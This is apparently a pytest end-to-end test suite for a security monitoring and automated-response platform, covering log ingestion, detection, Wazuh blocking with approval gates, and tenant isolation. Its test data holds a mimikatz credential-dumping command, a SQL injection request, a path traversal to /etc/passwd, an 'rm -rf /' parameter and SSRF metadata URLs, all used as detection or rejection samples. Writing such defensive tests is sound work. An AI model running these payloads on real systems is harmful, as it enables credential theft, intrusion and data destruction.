"""
End-to-end tests for multi-source ingestion, detection, grouping
and policy-controlled response.

External systems (Wazuh API, webhooks) are replaced by fakes.
"""

import os
from datetime import datetime, timedelta, timezone

import pytest
from fastapi.testclient import TestClient
from sqlalchemy import create_engine
from sqlalchemy.orm import sessionmaker
from sqlalchemy.pool import StaticPool

from app.core.auth import get_current_user
from app.core.database import Base
from app.core.tenant import get_db
from app.main import app
from app.models.alert import Alert
from app.models.event import Event
from app.models.incident import Incident
from app.models.incident_alert import IncidentAlert
from app.models.organization import Organization
from app.models.response_action import ResponseAction
from app.models.user import User
from app.services import automated_response
from app.services.soar.wazuh_provider import wazuh_provider
from app.services.soar.webhook_provider import webhook_provider


# ---------------------------------------------------------
# Fakes for outbound providers
# ---------------------------------------------------------


class FakeResponse:
    def __init__(self, status_code, body):
        self.status_code = status_code
        self._body = body

    def json(self):
        return self._body


class FakeWazuhSession:
    """Records calls and answers like a Wazuh 4.x manager."""

    calls: list = []

    def __init__(self):
        self.verify = True

    def __enter__(self):
        return self

    def __exit__(self, *args):
        return False

    def post(self, url, auth=None, timeout=None, **kwargs):
        FakeWazuhSession.calls.append(("POST", url, auth))
        return FakeResponse(200, {"data": {"token": "fake-jwt"}})

    def put(self, url, params=None, headers=None, json=None, timeout=None):
        FakeWazuhSession.calls.append(("PUT", url, params, json))
        agents = (params or {}).get("agents_list", "all").split(",")
        return FakeResponse(200, {
            "data": {
                "affected_items": agents,
                "total_affected_items": len(agents),
                "failed_items": [],
            },
            "message": "AR command was sent to all agents",
            "error": 0,
        })


class FakeWebhookSession(FakeWazuhSession):
    def post(self, url, json=None, headers=None, timeout=None, **kwargs):
        FakeWebhookSession.calls.append(("WEBHOOK", url, json))
        return FakeResponse(200, {})


# ---------------------------------------------------------
# Fixtures
# ---------------------------------------------------------


@pytest.fixture
def env(monkeypatch):
    # Set SEER_TEST_POSTGRES_URL to run against a real, empty,
    # throwaway PostgreSQL database (all tables are dropped after).
    postgres_url = os.getenv("SEER_TEST_POSTGRES_URL")

    if postgres_url:
        engine = create_engine(postgres_url)
    else:
        engine = create_engine(
            "sqlite://",
            connect_args={"check_same_thread": False},
            poolclass=StaticPool,
        )

    Base.metadata.drop_all(bind=engine)
    Base.metadata.create_all(bind=engine)
    TestSession = sessionmaker(bind=engine, autoflush=False, autocommit=False)
    db = TestSession()

    # Background automation opens its own sessions on the test DB.
    monkeypatch.setattr(automated_response, "automation_session_factory", TestSession)

    FakeWazuhSession.calls = []
    FakeWebhookSession.calls = []
    monkeypatch.setattr(wazuh_provider, "_session_factory", FakeWazuhSession)
    monkeypatch.setattr(webhook_provider, "_session_factory", FakeWebhookSession)
    monkeypatch.delenv("SEER_PROTECTED_NETWORKS", raising=False)

    orgs, users = {}, {}

    for slug in ("acme", "other"):
        org = Organization(name=slug.title(), slug=slug)
        db.add(org)
        db.flush()
        orgs[slug] = org

        for role in ("ORG_ADMIN", "ANALYST"):
            user = User(
                organization_id=org.id,
                email=f"{role.lower()}@{slug}.test",
                password_hash="test-only",
                role=role,
                is_active=True,
            )
            db.add(user)
            db.flush()
            users[(slug, role)] = user

    db.commit()

    acting = {"user": users[("acme", "ORG_ADMIN")]}

    def override_db():
        yield db

    app.dependency_overrides[get_db] = override_db
    app.dependency_overrides[get_current_user] = lambda: acting["user"]

    from app.api import ingest as ingest_api
    ingest_api.rate_limiter._hits.clear()

    client = TestClient(app)

    class Env:
        pass

    e = Env()
    e.db, e.client, e.orgs, e.users, e.acting = db, client, orgs, users, acting

    def act_as(slug, role):
        acting["user"] = users[(slug, role)]

    def seer_key(slug="acme"):
        act_as(slug, "ORG_ADMIN")
        response = client.post(
            "/api/v1/integrations/credentials",
            json={"name": f"seer-{slug}", "provider": "seer"},
        )
        assert response.status_code == 201, response.text
        act_as("acme", "ORG_ADMIN")
        return response.json()["api_key"]

    def wazuh_integration():
        response = client.post(
            "/api/v1/integrations/configs/",
            json={
                "provider": "wazuh",
                "name": "Lab manager",
                "base_url": "https://192.0.2.10:55000",
                "username": "seer-ar",
                "secret": "lab-only-password",
                "verify_tls": False,
            },
        )
        assert response.status_code == 201, response.text
        assert "secret" not in response.json()
        return response.json()["id"]

    def policy(**body):
        response = client.post("/api/v1/response-policies/", json=body)
        assert response.status_code == 201, response.text
        return response.json()

    e.act_as, e.seer_key, e.wazuh_integration, e.policy = (
        act_as, seer_key, wazuh_integration, policy,
    )

    try:
        yield e
    finally:
        app.dependency_overrides.clear()
        db.close()
        Base.metadata.drop_all(bind=engine)
        engine.dispose()


def ssh_failures(ip="203.0.113.50", count=6, user="root", start=None):
    start = start or datetime.now(timezone.utc) - timedelta(minutes=1)
    lines = []

    for index in range(count):
        ts = (start + timedelta(seconds=index)).strftime("%Y-%m-%dT%H:%M:%S+00:00")
        lines.append(
            f"{ts} web-01 sshd[{1000 + index}]: Failed password for {user} "
            f"from {ip} port {40000 + index} ssh2"
        )

    return "\n".join(lines)


def post_lines(e, source, key, text):
    return e.client.post(
        f"/api/v1/ingest/{source}",
        content=text,
        headers={"X-SEER-API-Key": key, "Content-Type": "text/plain"},
    )


def post_json(e, source, key, body):
    return e.client.post(
        f"/api/v1/ingest/{source}",
        json=body,
        headers={"X-SEER-API-Key": key},
    )


# ---------------------------------------------------------
# Ingestion
# ---------------------------------------------------------


def test_linux_auth_lines_are_normalized_and_replays_are_dropped(env):
    key = env.seer_key()
    lines = ssh_failures(count=3)

    first = post_lines(env, "linux_syslog", key, lines)
    assert first.status_code == 200, first.text
    assert first.json()["stored"] == 3

    events = env.db.query(Event).filter(Event.source == "linux").all()
    assert {e.event_type for e in events} == {"authentication_failure"}
    assert {e.source_ip for e in events} == {"203.0.113.50"}
    assert events[0].username == "root"
    assert events[0].hostname == "web-01"
    assert events[0].raw_data["line"].startswith(events[0].timestamp.strftime("%Y"))

    # The exact same delivery again (e.g. a shipper retry).
    replay = post_lines(env, "linux_syslog", key, lines)
    assert replay.json()["stored"] == 0
    assert replay.json()["duplicates"] == 3


def test_fluent_bit_wrapped_lines_are_unwrapped(env):
    key = env.seer_key()
    lines = ssh_failures(count=2).splitlines()

    response = post_json(env, "linux_syslog", key, [
        {"date": 1764338521.0, "log": line} for line in lines
    ])

    assert response.json()["stored"] == 2
    event = env.db.query(Event).filter(Event.source == "linux").first()
    assert event.event_type == "authentication_failure"
    assert event.raw_data["log"] in lines


def test_wrong_key_type_and_unknown_source_are_refused(env):
    env.act_as("acme", "ORG_ADMIN")
    wazuh_key = env.client.post(
        "/api/v1/integrations/credentials",
        json={"name": "w", "provider": "wazuh"},
    ).json()["api_key"]

    assert post_lines(env, "linux_syslog", wazuh_key, "x").status_code == 401
    assert post_lines(env, "linux_syslog", "nope.nope", "x").status_code == 401
    assert post_lines(env, "mainframe", env.seer_key(), "x").status_code == 404


def test_events_belong_to_the_key_owner_not_the_payload(env):
    other_key = env.seer_key("other")

    post_json(env, "generic", other_key, {
        "event_type": "authentication_failure",
        "source_ip": "198.51.100.9",
        "tenant_id": env.orgs["acme"].id,  # must be ignored
    })

    event = env.db.query(Event).filter(Event.source_ip == "198.51.100.9").one()
    assert event.tenant_id == env.orgs["other"].id


def test_windows_failed_logon_and_sysmon_credential_dumping(env):
    key = env.seer_key()

    response = post_json(env, "windows", key, [
        {
            "winlog": {
                "event_id": 4625,
                "channel": "Security",
                "computer_name": "DC01",
                "record_id": 991,
                "event_data": {
                    "TargetUserName": "administrator",
                    "IpAddress": "203.0.113.77",
                    "LogonType": "3",
                    "Status": "0xc000006d",
                    "SubStatus": "0xc000006a",
                },
            },
            "@timestamp": datetime.now(timezone.utc).isoformat(),
        },
        {
            "EventID": 1,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "Computer": "WS-22",
            "EventData": {
                "Image": "C:\\Users\\bob\\mimikatz.exe",
                "CommandLine": "mimikatz.exe sekurlsa::logonpasswords",
                "User": "CORP\\bob",
            },
        },
    ])

    body = response.json()
    assert body["stored"] == 2
    assert len(body["alerts_created"]) == 1

    failure = env.db.query(Event).filter(Event.windows_event_id == "4625").one()
    assert failure.event_type == "authentication_failure"
    assert failure.source_ip == "203.0.113.77"
    assert failure.logon_type == "3"

    alert = env.db.get(Alert, body["alerts_created"][0])
    assert alert.severity == 5
    assert "Credential dumping" in alert.title


def test_firewall_ips_and_ufw_lines(env):
    key = env.seer_key()

    response = post_lines(env, "firewall", key, "\n".join([
        "[UFW BLOCK] IN=eth0 OUT= SRC=198.51.100.23 DST=10.0.0.5 PROTO=TCP SPT=51515 DPT=3389",
        'date=2026-11-28 time=14:00:01 devname="FGT-HQ" type="utm" subtype="ips" '
        'srcip=198.51.100.23 dstip=10.0.0.5 dstport=445 action="dropped" '
        'severity="critical" attack="MS.SMB.Server.SMBv1.Remote.Code.Execution"',
    ]))

    body = response.json()
    assert body["stored"] == 2

    ufw = env.db.query(Event).filter(Event.destination_port == 3389).one()
    assert ufw.event_type == "firewall_deny"

    alert = env.db.get(Alert, body["alerts_created"][0])
    assert alert.severity == 5
    assert "SMBv1" in alert.title


def test_web_brute_force_attempts_and_sql_injection(env):
    key = env.seer_key()
    now = datetime.now(timezone.utc).strftime("%d/%b/%Y:%H:%M:%S +0000")

    response = post_lines(env, "web_access", key, "\n".join([
        f'203.0.113.9 - - [{now}] "POST /wp-login.php HTTP/1.1" 401 512 "-" "curl/8"',
        f'203.0.113.9 - - [{now}] "GET /item?id=1%20UNION%20SELECT%20password%20FROM%20users HTTP/1.1" 200 9 "-" "sqlmap/1.8"',
    ]))

    assert response.json()["stored"] == 2

    login = env.db.query(Event).filter(Event.event_type == "authentication_failure").one()
    assert login.source_ip == "203.0.113.9"

    alert = env.db.get(Alert, response.json()["alerts_created"][0])
    assert "SQL injection" in alert.title


def test_delivered_phishing_email_is_a_critical_alert(env):
    key = env.seer_key()

    response = post_json(env, "email", key, {
        "SenderAddress": "ceo@examp1e.com",
        "RecipientAddress": "finance@acme.test",
        "Subject": "Urgent wire transfer",
        "FromIP": "198.51.100.66",
        "Status": "Delivered",
        "ThreatTypes": "Phish",
        "MessageId": "<abc@examp1e.com>",
    })

    alert = env.db.get(Alert, response.json()["alerts_created"][0])
    assert alert.severity == 5
    assert "malicious email" in alert.title


def test_repeated_mitm_signal_stays_one_alert(env):
    key = env.seer_key()
    arp = {
        "event_type": "arp_spoofing",
        "hostname": "WS-22",
        "source_ip": "10.0.0.66",
        "destination_ip": "10.0.0.1",
        "metadata": {"old_mac": "aa:aa:aa:aa:aa:01", "new_mac": "bb:bb:bb:bb:bb:66"},
    }

    first = post_json(env, "generic", key, {**arp, "id": "arp-1"})
    second = post_json(env, "generic", key, {**arp, "id": "arp-2"})

    assert len(first.json()["alerts_created"]) == 1
    assert second.json()["alerts_created"] == []
    assert second.json()["alerts_grouped"] == 1

    alerts = env.db.query(Alert).filter(Alert.rule_name == "generic:mitm:arp_spoofing").all()
    assert len(alerts) == 1
    assert alerts[0].severity == 5


def test_port_scan_rule_fires_once_per_scanner(env):
    key = env.seer_key()

    response = env.client.post("/api/v1/detection-rules/", json={
        "name": "Port scan",
        "rule_type": "port_scan",
        "threshold": 15,
        "window_minutes": 5,
        "severity": 4,
    })
    assert response.status_code in (200, 201), response.text

    def scan(ports):
        return "\n".join(
            f"[UFW BLOCK] IN=eth0 SRC=198.51.100.99 DST=10.0.0.5 PROTO=TCP SPT=40000 DPT={port}"
            for port in ports
        )

    post_lines(env, "firewall", key, scan(range(1, 21)))
    post_lines(env, "firewall", key, scan(range(21, 41)))

    env.db.expire_all()
    alerts = env.db.query(Alert).filter(Alert.title == "Port scan from 198.51.100.99").all()
    assert len(alerts) == 1


# ---------------------------------------------------------
# Response: brute force -> block on Wazuh agents
# ---------------------------------------------------------


def test_brute_force_is_detected_and_block_waits_for_approval(env):
    key = env.seer_key()
    integration_id = env.wazuh_integration()
    env.policy(
        action_name="block_ip",
        enabled=True,
        minimum_severity=3,
        parameters={"agent_ids": ["001", "002"]},
    )

    post_lines(env, "linux_syslog", key, ssh_failures(count=6))

    env.db.expire_all()
    alert = env.db.query(Alert).filter(Alert.rule_name == "repeated_failed_logins").one()
    response = env.db.query(ResponseAction).filter(ResponseAction.alert_id == alert.id).one()

    # Destructive actions never run without a human, but SEER
    # already resolved exactly what will be blocked.
    assert response.status == "PENDING_APPROVAL"
    assert response.parameters["ip"] == "203.0.113.50"
    assert response.parameters["agent_ids"] == ["001", "002"]
    assert response.parameters["integration_config_id"] == integration_id
    assert FakeWazuhSession.calls == []

    # Approving executes immediately.
    env.act_as("acme", "ANALYST")
    decided = env.client.post(
        f"/api/v1/responses/{response.id}/decision",
        json={"decision": "APPROVED", "comments": "confirmed attacker"},
    )
    assert decided.status_code == 200, decided.text
    assert decided.json()["status"] == "SUCCEEDED"
    assert decided.json()["approved_at"] is not None
    assert decided.json()["execution_result"]["affected_agents"] == ["001", "002"]

    put = [call for call in FakeWazuhSession.calls if call[0] == "PUT"][0]
    assert put[2] == {"agents_list": "001,002"}
    assert put[3] == {"command": "!firewall-drop", "alert": {"data": {"srcip": "203.0.113.50"}}}


def test_same_attacker_gets_one_block_request(env):
    key = env.seer_key()
    env.wazuh_integration()
    env.policy(action_name="block_ip", enabled=True, minimum_severity=1,
               parameters={"agent_ids": ["001"]})

    for name in ("SSH a", "SSH b"):
        env.client.post("/api/v1/detection-rules/", json={
            "name": name, "rule_type": "repeated_failed_logins",
            "threshold": 5, "window_minutes": 5, "severity": 4,
        })

    post_lines(env, "linux_syslog", key, ssh_failures(count=6))

    env.db.expire_all()
    statuses = sorted(r.status for r in env.db.query(ResponseAction).all())
    assert statuses == ["CANCELLED", "PENDING_APPROVAL"]


def test_protected_networks_are_never_blocked(env, monkeypatch):
    monkeypatch.setenv("SEER_PROTECTED_NETWORKS", "203.0.113.0/24")
    key = env.seer_key()
    env.wazuh_integration()
    env.policy(action_name="block_ip", enabled=True, minimum_severity=1,
               parameters={"agent_ids": ["001"]})

    post_lines(env, "linux_syslog", key, ssh_failures(count=6))

    env.db.expire_all()
    assert env.db.query(Alert).count() == 1
    assert env.db.query(ResponseAction).count() == 0

    env.act_as("acme", "ANALYST")
    alert = env.db.query(Alert).one()
    manual = env.client.post("/api/v1/responses/", json={
        "alert_id": alert.id, "action_name": "block_ip", "parameters": {"ip": "127.0.0.1"},
    })
    assert manual.status_code == 422


def test_automated_incidents_group_alerts_from_one_attacker(env):
    key = env.seer_key()
    env.policy(action_name="create_incident", enabled=True,
               auto_execute=True, minimum_severity=1)

    # Two different findings from the same attacker IP.
    now = datetime.now(timezone.utc).strftime("%d/%b/%Y:%H:%M:%S +0000")
    post_lines(env, "linux_syslog", key, ssh_failures(ip="198.51.100.5", count=6))
    post_lines(env, "web_access", key,
               f'198.51.100.5 - - [{now}] "GET /../../etc/passwd HTTP/1.1" 404 0 "-" "x"')

    env.db.expire_all()
    incidents = env.db.query(Incident).all()
    assert len(incidents) == 1
    assert incidents[0].created_by is None
    assert "198.51.100.5" in incidents[0].title
    assert env.db.query(IncidentAlert).filter(
        IncidentAlert.incident_id == incidents[0].id
    ).count() == 2


def test_notify_runs_automatically_through_webhook(env):
    key = env.seer_key()
    env.client.post("/api/v1/integrations/configs/", json={
        "provider": "webhook", "name": "SOC channel",
        "base_url": "https://198.51.100.200/hooks/soc",
    })
    env.policy(action_name="notify", enabled=True, auto_execute=True, minimum_severity=4)

    post_json(env, "generic", key, {"event_type": "malware_detected", "hostname": "WS-9"})

    env.db.expire_all()
    response = env.db.query(ResponseAction).one()
    assert response.status == "SUCCEEDED"
    assert "Malware detected on WS-9" in FakeWebhookSession.calls[0][2]["text"]


# ---------------------------------------------------------
# API safety and regressions
# ---------------------------------------------------------


def test_responses_api_is_reachable_for_analysts(env):
    # Regression: require_roles(WRITERS) used to reject everyone.
    env.act_as("acme", "ANALYST")
    assert env.client.get("/api/v1/responses/").status_code == 200


@pytest.mark.parametrize("url", [
    "http://169.254.169.254/latest/meta-data",
    "https://127.0.0.1:55000",
])
def test_integrations_cannot_target_metadata_or_loopback(env, url):
    response = env.client.post("/api/v1/integrations/configs/", json={
        "provider": "wazuh", "name": "bad", "base_url": url,
    })
    assert response.status_code == 422


def test_policy_api_rejects_unimplemented_actions_and_unknown_parameters(env):
    assert env.client.post("/api/v1/response-policies/", json={
        "action_name": "isolate_host",
    }).status_code == 422

    assert env.client.post("/api/v1/response-policies/", json={
        "action_name": "block_ip", "parameters": {"command": "!restart-wazuh"},
    }).status_code == 422

    assert env.client.post("/api/v1/response-policies/", json={
        "action_name": "block_ip", "parameters": {"shell": "rm -rf /"},
    }).status_code == 422

    env.act_as("acme", "ANALYST")
    assert env.client.post("/api/v1/response-policies/", json={
        "action_name": "notify",
    }).status_code == 403


def test_policies_and_integrations_are_tenant_scoped(env):
    integration_id = env.wazuh_integration()
    env.policy(action_name="block_ip", parameters={"integration_config_id": integration_id})

    env.act_as("other", "ORG_ADMIN")
    assert env.client.get("/api/v1/response-policies/").json() == []
    assert env.client.get("/api/v1/integrations/configs/").json() == []
    assert env.client.post("/api/v1/response-policies/", json={
        "action_name": "block_ip",
        "parameters": {"integration_config_id": integration_id},
    }).status_code == 422


def test_source_status_and_key_management(env):
    key = env.seer_key()
    post_lines(env, "linux_syslog", key, ssh_failures(count=3))
    post_json(env, "email", key, {"sender": "a@x.test", "recipient": "b@acme.test"})

    status_rows = env.client.get("/api/v1/ingest/status").json()
    by_source = {row["source"]: row for row in status_rows}
    assert by_source["linux"]["events_24h"] == 3
    assert by_source["email"]["total_events"] == 1
    assert by_source["linux"]["last_event_at"] is not None

    keys = env.client.get("/api/v1/integrations/credentials").json()
    assert len(keys) == 1
    assert "api_key" not in keys[0] and "key_hash" not in keys[0]
    assert keys[0]["last_used_at"] is not None

    revoked = env.client.post(f"/api/v1/integrations/credentials/{keys[0]['id']}/revoke")
    assert revoked.json()["is_active"] is False
    assert post_lines(env, "linux_syslog", key, "x").status_code == 401

    # Other organizations cannot see or revoke this key.
    env.act_as("other", "ORG_ADMIN")
    assert env.client.get("/api/v1/integrations/credentials").json() == []
    assert env.client.get("/api/v1/ingest/status").json() == []
    assert env.client.post(
        f"/api/v1/integrations/credentials/{keys[0]['id']}/revoke"
    ).status_code == 404


# ---------------------------------------------------------
# Device registry (data sources)
# ---------------------------------------------------------


def add_device(env, product, name, **extra):
    env.act_as("acme", "ORG_ADMIN")
    response = env.client.post(
        "/api/v1/data-sources/",
        json={"product": product, "name": name, **extra},
    )
    assert response.status_code == 201, response.text
    return response.json()


def test_connected_device_reports_health_after_real_logs(env):
    device = add_device(env, "linux_server", "web-01", hostname="10.0.0.21")

    assert device["api_key"].startswith(device["key_prefix"] + ".")
    assert device["ingest_path"] == "/api/v1/ingest/linux_syslog"
    assert device["events_received"] == 0

    post_lines(env, "linux_syslog", device["api_key"], ssh_failures(count=6))

    status = env.client.get(f"/api/v1/data-sources/{device['id']}").json()
    assert status["events_received"] == 6
    assert status["last_event_at"] is not None
    assert "authentication_failure" in status["last_event_summary"]
    assert "203.0.113.50" in status["last_event_summary"]
    assert "api_key" not in status

    # Its logs drive detection like any other source.
    env.db.expire_all()
    assert env.db.query(Alert).filter(Alert.rule_name == "repeated_failed_logins").count() == 1


def test_device_key_only_works_for_its_own_log_type(env):
    device = add_device(env, "linux_server", "web-01")

    response = post_json(env, "email", device["api_key"], {
        "SenderAddress": "x@evil.test", "RecipientAddress": "ceo@acme.test",
        "ThreatTypes": "Phish", "Status": "Delivered",
    })
    assert response.status_code == 403
    assert "web-01" in response.json()["detail"]


def test_rotating_and_revoking_device_keys(env):
    device = add_device(env, "fortigate", "HQ FortiGate")
    old_key = device["api_key"]

    rotated = env.client.post(f"/api/v1/data-sources/{device['id']}/rotate-key").json()
    assert rotated["api_key"] != old_key

    line = "[UFW BLOCK] IN=eth0 SRC=198.51.100.7 DST=10.0.0.5 PROTO=TCP SPT=1 DPT=22"
    assert post_lines(env, "firewall", old_key, line).status_code == 401
    assert post_lines(env, "firewall", rotated["api_key"], line).status_code == 200

    revoked = env.client.post(f"/api/v1/data-sources/{device['id']}/revoke").json()
    assert revoked["key_active"] is False
    assert post_lines(env, "firewall", rotated["api_key"], line + " ").status_code == 401


def test_device_registry_is_admin_only_and_tenant_scoped(env):
    device = add_device(env, "nginx", "shop")

    env.act_as("acme", "ANALYST")
    assert env.client.get("/api/v1/data-sources/").status_code == 200
    assert env.client.post("/api/v1/data-sources/", json={
        "product": "nginx", "name": "x",
    }).status_code == 403

    env.act_as("other", "ORG_ADMIN")
    assert env.client.get("/api/v1/data-sources/").json() == []
    assert env.client.get(f"/api/v1/data-sources/{device['id']}").status_code == 404
    assert env.client.post(f"/api/v1/data-sources/{device['id']}/revoke").status_code == 404

    env.act_as("acme", "ORG_ADMIN")
    assert env.client.post("/api/v1/data-sources/", json={
        "product": "mainframe", "name": "x",
    }).status_code == 422


def test_fluent_bit_windows_records_with_string_inserts(env):
    device = add_device(env, "windows_security", "DC01")
    inserts = [""] * 21
    inserts[5], inserts[7], inserts[9] = "administrator", "0xc000006d", "0xc000006a"
    inserts[10], inserts[19], inserts[20] = "10", "203.0.113.88", "50123"

    records = [
        {
            "ProviderName": "Microsoft-Windows-Security-Auditing",
            "EventID": 4625,
            "Channel": "Security",
            "Computer": "DC01",
            "EventRecordID": 9000 + i,
            "TimeCreated": datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S +0000"),
            "StringInserts": inserts,
        }
        for i in range(6)
    ]

    assert post_json(env, "windows", device["api_key"], records).json()["stored"] == 6

    event = env.db.query(Event).filter(Event.windows_event_id == "4625").first()
    assert event.source_ip == "203.0.113.88"
    assert event.username == "administrator"
    assert event.logon_type == "10"

    env.db.expire_all()
    alert = env.db.query(Alert).filter(Alert.rule_name == "repeated_failed_logins").one()
    assert "203.0.113.88" in alert.title


def test_adding_a_port_scan_rule_keeps_default_brute_force_detection(env):
    key = env.seer_key()
    env.client.post("/api/v1/detection-rules/", json={
        "name": "Port scan", "rule_type": "port_scan",
        "threshold": 15, "window_minutes": 5, "severity": 4,
    })

    post_lines(env, "linux_syslog", key, ssh_failures(count=6))

    env.db.expire_all()
    assert env.db.query(Alert).filter(
        Alert.title == "Repeated failed logins from 203.0.113.50"
    ).count() == 1


def test_scheduler_runs_detection_for_organizations_without_rules(env, monkeypatch):
    from app.services import scheduler

    seen = []
    monkeypatch.setattr(scheduler, "SessionLocal", lambda: env.db.__class__(bind=env.db.get_bind()))
    monkeypatch.setattr(
        scheduler, "detect_configured_rules",
        lambda db, tenant_id, now: seen.append(tenant_id) or [],
    )

    scheduler.run_scheduled_detection()

    assert sorted(seen) == sorted([env.orgs["acme"].id, env.orgs["other"].id])


def test_sophos_denied_and_m365_quarantine(env):
    key = env.seer_key()

    post_lines(env, "firewall", key,
               'device="SFW" date=2026-11-28 time=19:00:00 log_type="Firewall" '
               'log_subtype="Denied" src_ip=198.51.100.31 dst_ip=10.0.0.9 '
               'src_port=51000 dst_port=3389 protocol="TCP"')
    event = env.db.query(Event).filter(Event.source_ip == "198.51.100.31").one()
    assert event.event_type == "firewall_deny"
    assert event.destination_port == 3389

    response = post_json(env, "email", key, {
        "Received": datetime.now(timezone.utc).isoformat(),
        "SenderAddress": "invoice@bad.test", "RecipientAddress": "ap@acme.test",
        "Subject": "EICAR", "Status": "Quarantined", "FromIP": "198.51.100.32",
        "MessageTraceId": "3f2d6a4e-0000-0000-0000-000000000001",
    })
    alert = env.db.get(Alert, response.json()["alerts_created"][0])
    assert alert.severity == 2
    assert "quarantined" in alert.title


# ---------------------------------------------------------
# Events explorer API
# ---------------------------------------------------------


def test_events_are_paged_searchable_and_tenant_scoped(env):
    key = env.seer_key()
    post_lines(env, "linux_syslog", key, ssh_failures(count=6, ip="203.0.113.60", user="alice"))
    post_json(env, "generic", key, {
        "event_type": "arp_spoofing", "hostname": "WS-22", "source_ip": "10.0.0.66",
        "timestamp": (datetime.now(timezone.utc) - timedelta(days=3)).isoformat(),
    })

    page = env.client.get("/api/v1/events/", params={"limit": 4})
    assert page.status_code == 200
    assert len(page.json()) == 4
    assert page.headers["X-Total-Count"] == "7"

    found = env.client.get("/api/v1/events/", params={"q": "alice"}).json()
    assert len(found) == 6 and {e["username"] for e in found} == {"alice"}

    recent = env.client.get("/api/v1/events/", params={"hours": 24})
    assert recent.headers["X-Total-Count"] == "6"

    no_noise = env.client.get("/api/v1/events/", params={"exclude_event_type": "authentication_failure"})
    assert no_noise.headers["X-Total-Count"] == "1"

    severe = env.client.get("/api/v1/events/", params={"min_severity": 5}).json()
    assert [e["event_type"] for e in severe] == ["arp_spoofing"]

    facets = env.client.get("/api/v1/events/facets").json()
    assert {"value": "linux", "count": 6} in facets["sources"]
    assert {"value": "authentication_failure", "count": 6} in facets["event_types"]

    detail = env.client.get(f"/api/v1/events/{found[0]['id']}").json()
    assert detail["raw_data"]["line"].endswith("ssh2")

    env.act_as("other", "ORG_ADMIN")
    assert env.client.get("/api/v1/events/").json() == []
    assert env.client.get(f"/api/v1/events/{found[0]['id']}").status_code == 404
    assert env.client.get("/api/v1/events/facets").json() == {"sources": [], "event_types": []}


# ---------------------------------------------------------
# Workspace endpoints used by the dashboard pages
# ---------------------------------------------------------


def test_workspace_endpoints(env):
    key = env.seer_key()
    env.policy(action_name="create_incident", enabled=True, auto_execute=True, minimum_severity=1)
    post_lines(env, "linux_syslog", key, ssh_failures(count=6))

    env.db.expire_all()
    alert = env.db.query(Alert).one()
    incident = env.db.query(Incident).one()

    assert env.client.get("/api/v1/organization").json()["name"] == "Acme"
    assert env.client.get(f"/api/v1/alerts/{alert.id}").json()["title"].startswith("Repeated")

    timeline = env.client.get(f"/api/v1/incidents/{incident.id}/timeline").json()
    # The automated response is requested, then it creates the incident;
    # databases with coarse timestamps may record both at the same moment.
    by_action = {entry["action"]: entry for entry in timeline}
    assert {"INCIDENT_CREATED", "create_incident"} <= set(by_action)
    assert by_action["create_incident"]["actor"] == "SEER (automated)"
    assert by_action["create_incident"]["details"]["status"] == "SUCCEEDED"

    succeeded = env.client.get("/api/v1/responses/", params={"status": "succeeded"}).json()
    assert len(succeeded) == 1
    assert env.client.get("/api/v1/responses/", params={"status": "FAILED"}).json() == []

    # Viewers can read incidents but not change them.
    viewer = User(organization_id=env.orgs["acme"].id, email="viewer@acme.test",
                  password_hash="x", role="VIEWER", is_active=True)
    env.db.add(viewer)
    env.db.commit()
    env.acting["user"] = viewer
    assert env.client.get("/api/v1/incidents").status_code == 200
    assert env.client.post(f"/api/v1/incidents/{incident.id}/status",
                           json={"status": "INVESTIGATING"}).status_code == 403

    env.act_as("acme", "ANALYST")
    assignable = {u["email"] for u in env.client.get("/api/v1/users/assignable").json()}
    assert assignable == {"org_admin@acme.test", "analyst@acme.test"}

    env.act_as("other", "ORG_ADMIN")
    assert env.client.get(f"/api/v1/alerts/{alert.id}").status_code == 404
    assert env.client.get(f"/api/v1/incidents/{incident.id}/timeline").status_code == 404


def test_role_changes_protect_the_last_admin(env):
    admin = env.users[("acme", "ORG_ADMIN")]
    analyst = env.users[("acme", "ANALYST")]

    assert env.client.patch(f"/api/v1/users/{admin.id}/role", json={"role": "VIEWER"}).status_code == 400

    promoted = env.client.patch(f"/api/v1/users/{analyst.id}/role", json={"role": "org_admin"})
    assert promoted.json()["role"] == "ORG_ADMIN"

    env.act_as("acme", "ANALYST")  # now an admin
    demoted = env.client.patch(f"/api/v1/users/{admin.id}/role", json={"role": "ANALYST"})
    assert demoted.status_code == 200

    env.act_as("acme", "ORG_ADMIN")  # the original admin is now an analyst
    assert env.client.patch(f"/api/v1/users/{analyst.id}/role", json={"role": "VIEWER"}).status_code == 403

    env.acting["user"] = analyst
    assert env.client.patch(f"/api/v1/users/{admin.id}/deactivate").json()["is_active"] is False
    assert env.client.patch(f"/api/v1/users/{admin.id}/reactivate").json()["is_active"] is True


# ---------------------------------------------------------
# Real device verification
# ---------------------------------------------------------


def test_connection_test_proves_reachability_without_counting_as_logs(env):
    device = add_device(env, "windows_sysmon", "FIN-LAPTOP-12")

    response = env.client.post(
        "/api/v1/ingest/test",
        headers={"X-SEER-API-Key": device["api_key"], "X-Forwarded-For": "10.0.0.44"},
    )
    assert response.status_code == 200
    assert response.json()["device"] == "FIN-LAPTOP-12"
    assert response.json()["send_logs_to"] == "/api/v1/ingest/windows"

    status = env.client.get(f"/api/v1/data-sources/{device['id']}").json()
    assert status["last_test_at"] is not None
    assert status["last_test_ip"] == "10.0.0.44"
    # Reachable, but no logs yet: the device is not "reporting".
    assert status["events_received"] == 0
    assert env.db.query(Event).count() == 0

    assert env.client.post("/api/v1/ingest/test", headers={"X-SEER-API-Key": "nope.nope"}).status_code == 401


def test_device_events_are_the_real_logs_it_sent(env):
    web01 = add_device(env, "linux_server", "web-01")
    web02 = add_device(env, "linux_server", "web-02")

    post_lines(env, "linux_syslog", web01["api_key"], ssh_failures(count=3, ip="203.0.113.71"))
    post_lines(env, "linux_syslog", web02["api_key"], ssh_failures(count=2, ip="203.0.113.72"))

    events01 = env.client.get(f"/api/v1/data-sources/{web01['id']}/events").json()
    events02 = env.client.get(f"/api/v1/data-sources/{web02['id']}/events").json()

    assert {e["source_ip"] for e in events01} == {"203.0.113.71"} and len(events01) == 3
    assert {e["source_ip"] for e in events02} == {"203.0.113.72"} and len(events02) == 2

    env.act_as("other", "ORG_ADMIN")
    assert env.client.get(f"/api/v1/data-sources/{web01['id']}/events").status_code == 404


def test_wazuh_manager_key_can_run_the_connection_test(env):
    manager = add_device(env, "wazuh", "HQ Wazuh")
    response = env.client.post("/api/v1/ingest/test", headers={"X-SEER-API-Key": manager["api_key"]})
    assert response.json()["send_logs_to"] == "/api/v1/integrations/wazuh/alerts"


def _sysmon(event_id, data, computer="WS-7"):
